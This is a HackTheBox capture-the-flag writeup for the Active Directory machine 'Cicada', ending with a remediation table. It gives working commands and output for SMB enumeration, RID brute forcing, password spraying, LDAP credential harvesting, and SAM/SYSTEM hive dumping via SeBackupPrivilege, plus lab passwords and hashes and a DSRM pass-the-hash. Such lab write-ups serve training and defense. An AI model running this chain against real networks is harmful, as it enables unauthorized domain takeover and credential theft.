# Cicada — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.164.79 | **Attacker IP:** 10.10.15.130

## Machine info

![Cicada machine card](images/01-machine-card.png)

## Summary

**Cicada** is a HackTheBox machine built around a chain of plaintext credential leaks across Active Directory services. A default password disclosed in an HR share is extended through RID brute forcing, an LDAP description attribute leak and a credential embedded in a backup script, ultimately recovering credentials for an account that holds WinRM access and membership in Backup Operators. That membership permits saving the SAM and SYSTEM hives locally, exposing a Directory Services Restore Mode account hash that is reused via pass-the-hash to gain Administrator access to the domain controller.

**Attack chain:** HR Share Password Leak → RID Brute Forcing → Password Spray → LDAP description Credential Leak → DEV Share Script Credential Leak → WinRM Access → SeBackupPrivilege Abuse via reg.exe → DSRM Hash Pass-the-Hash → Administrator

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.164.79

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-30 14:09:43Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
|_ssl-date: 2026-12-30T14:10:44+00:00; +7h00m00s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T14:10:44+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T14:10:44+00:00; +7h00m00s from scanner time.
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=CICADA-DC.cicada.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:CICADA-DC.cicada.htb
| Not valid before: 2024-08-22T20:24:16
|_Not valid after:  2025-08-22T20:24:16
|_ssl-date: 2026-12-30T14:10:44+00:00; +7h00m00s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: CICADA-DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 6h59m59s, deviation: 0s, median: 6h59m59s
| smb2-time: 
|   date: 2026-12-30T14:10:25
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

The scan confirmed a Windows domain controller named `CICADA-DC` for the `cicada.htb` domain, exposing Kerberos, LDAP and SMB, with signing enabled and required.

## 2. SMB Enumeration — HR Credential Leak

An anonymous SMB session was permitted, revealing two non-default shares alongside the usual administrative ones:

```
smbclient -L //10.129.164.79/ -N

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        DEV             Disk      
        HR              Disk      
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share 
        SYSVOL          Disk      Logon server share 
```

The `HR` share contained a file named `Notice from HR.txt`, retrieved and read locally:

```
cat Notice\ from\ HR.txt

Dear new hire!

Welcome to Cicada Corp! We're thrilled to have you join our team. As part of our security protocols, it's essential that you change your default password to something unique and secure.

Your default password is: Cicada$M6Corpb*@Lp#nZp!8

To change your password:

1. Log in to your Cicada Corp account** using the provided username and the default password mentioned above.
2. Once logged in, navigate to your account settings or profile settings section.
3. Look for the option to change your password. This will be labeled as "Change Password".
4. Follow the prompts to create a new password**. Make sure your new password is strong, containing a mix of uppercase letters, lowercase letters, numbers, and special characters.
5. After changing your password, make sure to save your changes.

Remember, your password is a crucial aspect of keeping your account secure. Please do not share your password with anyone, and ensure you use a complex password.

If you encounter any issues or need assistance with changing your password, don't hesitate to reach out to our support team at support@cicada.htb.

Thank you for your attention to this matter, and once again, welcome to the Cicada Corp team!

Best regards,
Cicada Corp
```

The letter disclosed a company-wide default password, `Cicada$M6Corpb*@Lp#nZp!8`.

## 3. User Enumeration and Password Spraying

With no valid usernames identified yet, RID cycling was attempted against the null SMB session:

```
nxc smb 10.129.164.79 -u guest -p '' --rid-brute

SMB         10.129.164.79   445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\guest: 
SMB         10.129.164.79   445    CICADA-DC        498: CICADA\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        500: CICADA\Administrator (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        501: CICADA\Guest (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        502: CICADA\krbtgt (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        512: CICADA\Domain Admins (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        513: CICADA\Domain Users (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        514: CICADA\Domain Guests (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        515: CICADA\Domain Computers (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        516: CICADA\Domain Controllers (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        517: CICADA\Cert Publishers (SidTypeAlias)
SMB         10.129.164.79   445    CICADA-DC        518: CICADA\Schema Admins (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        519: CICADA\Enterprise Admins (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        520: CICADA\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        521: CICADA\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        522: CICADA\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        525: CICADA\Protected Users (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        526: CICADA\Key Admins (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        527: CICADA\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        553: CICADA\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.164.79   445    CICADA-DC        571: CICADA\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.164.79   445    CICADA-DC        572: CICADA\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.164.79   445    CICADA-DC        1000: CICADA\CICADA-DC$ (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        1101: CICADA\DnsAdmins (SidTypeAlias)
SMB         10.129.164.79   445    CICADA-DC        1102: CICADA\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        1103: CICADA\Groups (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        1104: CICADA\john.smoulder (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        1105: CICADA\sarah.dantelia (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        1106: CICADA\michael.wrightson (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        1108: CICADA\david.orelious (SidTypeUser)
SMB         10.129.164.79   445    CICADA-DC        1109: CICADA\Dev Support (SidTypeGroup)
SMB         10.129.164.79   445    CICADA-DC        1601: CICADA\emily.oscars (SidTypeUser)
```

Alongside the default and built-in accounts, five real user accounts stood out: `john.smoulder`, `sarah.dantelia`, `michael.wrightson`, `david.orelious` and `emily.oscars`.

The usernames were extracted from the output and saved to a list:

```
cat users.txt | awk '{print $6}' | sed 's/CICADA\\//' > users.txt
```

That list was then sprayed against the default HR password:

```
nxc smb 10.129.164.79 -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue-on-success

SMB         10.129.164.79   445    CICADA-DC        [*] Windows Server 2022 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\Administrator:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\Guest:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\krbtgt:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Domain:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Domain:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Domain:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Domain:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Domain:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Cert:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Schema:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Enterprise:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Group:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Read-only:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Cloneable:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Protected:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Key:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Enterprise:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\RAS:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Allowed:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Denied:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\CICADA-DC$:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\DnsAdmins:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\DnsUpdateProxy:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\Groups:Cicada$M6Corpb*@Lp#nZp!8 (Guest)
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\john.smoulder:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\sarah.dantelia:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8 
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\david.orelious:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE 
SMB         10.129.164.79   445    CICADA-DC        [-] cicada.htb\emily.oscars:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
```

The spray confirmed the default password was still set on `michael.wrightson`'s account.

## 4. LDAP Enumeration — Credential Disclosure via description

An authenticated LDAP bind succeeded with `michael.wrightson`'s credentials:

```
ldapsearch -x -H ldap://10.129.164.79 -D "michael.wrightson@cicada.htb" -w 'Cicada$M6Corpb*@Lp#nZp!8' -b "DC=cicada,DC=htb"
```

Among the returned objects, `david.orelious`'s account carried a password directly in its `description` attribute:

```
dn: CN=David Orelious,CN=Users,DC=cicada,DC=htb
description: Just in case I forget my password is aRt$Lp#7t*VQ!3
sAMAccountName: david.orelious
```

The same dump showed `emily.oscars` as a member of two sensitive built-in groups:

```
dn: CN=Emily Oscars,CN=Users,DC=cicada,DC=htb
memberOf: CN=Remote Management Users,CN=Builtin,DC=cicada,DC=htb
memberOf: CN=Backup Operators,CN=Builtin,DC=cicada,DC=htb
sAMAccountName: emily.oscars
```

Remote Management Users granted WinRM access and Backup Operators carried the `SeBackupPrivilege`/`SeRestorePrivilege` rights.

## 5. Second Credential Leak via the DEV Share

The leaked password was then tested against SMB directly, granting `david.orelious` access to the `DEV` share:

```
smbclient //10.129.164.79/DEV -U cicada.htb/david.orelious%'aRt$Lp#7t*VQ!3'
```

Listing the share's contents revealed a PowerShell script:

```
smb: \> ls
  .                                   D        0  Thu Mar 14 08:31:39 2024
  ..                                  D        0  Thu Mar 14 08:21:29 2024
  Backup_script.ps1                   A      601  Wed Aug 28 13:28:22 2024

                4168447 blocks of size 4096. 478711 blocks available
```

The `Backup_script.ps1` file found there was downloaded and read, revealing a plaintext credential for `emily.oscars`:

```
$sourceDirectory = "C:\smb"
$destinationDirectory = "D:\Backup"

$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
$credentials = New-Object System.Management.Automation.PSCredential($username, $password)
$dateStamp = Get-Date -Format "yyyyMMdd_HHmmss"
$backupFileName = "smb_backup_$dateStamp.zip"
$backupFilePath = Join-Path -Path $destinationDirectory -ChildPath $backupFileName
Compress-Archive -Path $sourceDirectory -DestinationPath $backupFilePath
Write-Host "Backup completed successfully. Backup file saved to: $backupFilePath"
```

## 6. Initial Access as emily.oscars

The recovered credentials granted a WinRM session:

![Evil-WinRM session opened via leaked credentials](images/02-winrm-emily-oscars.png)

![User target file](images/03-user-flag.png)

## 7. Privilege Escalation to Administrator

The session held `SeBackupPrivilege` and `SeRestorePrivilege` enabled, a condition abusable with `reg.exe save` to export registry hives that are normally inaccessible.

```
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

The local `SAM` hive was saved, which `SeBackupPrivilege` allows regardless of normal ACLs:

```
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> reg save HKLM\SAM C:\Users\emily.oscars.CICADA\Desktop\sam.save

The operation completed successfully.
```

The same was done for the `SYSTEM` hive:

```
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> reg save HKLM\SYSTEM C:\Users\emily.oscars.CICADA\Desktop\system.save

The operation completed successfully.
```

Both files were downloaded and parsed with `secretsdump`, recovering the local `Administrator`'s NT hash:

```
impacket-secretsdump -sam sam.save -system system.save LOCAL

[*] Target system bootKey: 0x3c2b033757a49110a9ee680b46e8d620
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Cleaning up...
```

This local `Administrator` hash corresponds to the Directory Services Restore Mode account on the domain controller. The `DsrmAdminLogonBehavior` registry value was misconfigured to allow that account to authenticate over the network, so its hash could be reused directly against the domain controller's WinRM service.

Pass-the-hash authentication with that hash granted a WinRM session as `Administrator`:

![Evil-WinRM session opened via DSRM hash pass-the-hash](images/04-winrm-administrator.png)

![Root target file](images/05-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| A company-wide default password was disclosed in a plaintext file on an anonymously readable SMB share | Remove credentials from shared files and enforce a mandatory password change before any share access is granted |
| Null and guest SMB sessions allowed RID cycling to enumerate every domain username | Disable anonymous and guest SMB enumeration using the `RestrictAnonymous` registry value on all domain controllers |
| A user account stored a plaintext password in its `description` attribute, readable by any authenticated domain user via LDAP | Never store credentials in AD object attributes and audit existing objects for similar disclosures |
| A PowerShell backup script on a world-readable share contained a plaintext administrative credential | Store credentials in a managed secrets vault or a `gMSA` account instead of embedding them in scripts |
| `emily.oscars`'s membership in `Backup Operators` granted `SeBackupPrivilege` and `SeRestorePrivilege`, allowing the `SAM` and `SYSTEM` hives to be saved and parsed offline | Restrict `Backup Operators` membership to trusted administrative accounts and monitor `reg.exe save` usage |
| `DsrmAdminLogonBehavior` was misconfigured, allowing the DSRM `Administrator` hash to authenticate over the network like a domain account | Keep `DsrmAdminLogonBehavior` at its default value and rotate the DSRM password regularly |
